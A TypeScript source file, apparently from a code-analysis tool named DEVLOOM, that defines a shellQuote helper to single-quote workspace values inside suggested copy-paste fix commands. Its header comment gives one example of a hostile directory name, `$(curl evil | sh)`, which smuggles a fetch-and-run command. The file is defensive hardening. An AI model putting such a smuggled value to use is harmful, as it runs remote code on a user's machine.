/**
 * Shell-quoting for copy-only fix commands.
 *
 * DEVLOOM never executes anything, but several findings suggest a command
 * the user copies into a terminal (`git rm --cached <file>`, ...). Those
 * commands embed values taken from the analyzed workspace — file paths,
 * directory names, package names — and a workspace is untrusted input: a
 * cloned repository can contain a directory named `$(curl evil | sh)`.
 * Interpolating such a value inside double quotes (or unquoted) turns a
 * harmless suggestion into command injection the moment it is pasted.
 *
 * `shellQuote` returns the value unchanged when it consists only of
 * characters that are inert in POSIX shells, so ordinary paths stay
 * readable, and otherwise wraps it in single quotes — the only POSIX
 * quoting with no expansion at all — escaping embedded single quotes as
 * `'\''`. Single quotes are literal in PowerShell as well, so the result is
 * safe there too (a value containing `'` fails to parse in PowerShell
 * instead of executing anything).
 */

/** Characters that never trigger expansion, globbing or word splitting. */
const INERT = /^[A-Za-z0-9_@%+=:,./-]+$/;

/** Quotes `value` as a single, literal POSIX shell word. */
export function shellQuote(value: string): string {
  if (value !== '' && INERT.test(value)) return value;
  return `'${value.replace(/'/g, `'\\''`)}'`;
}
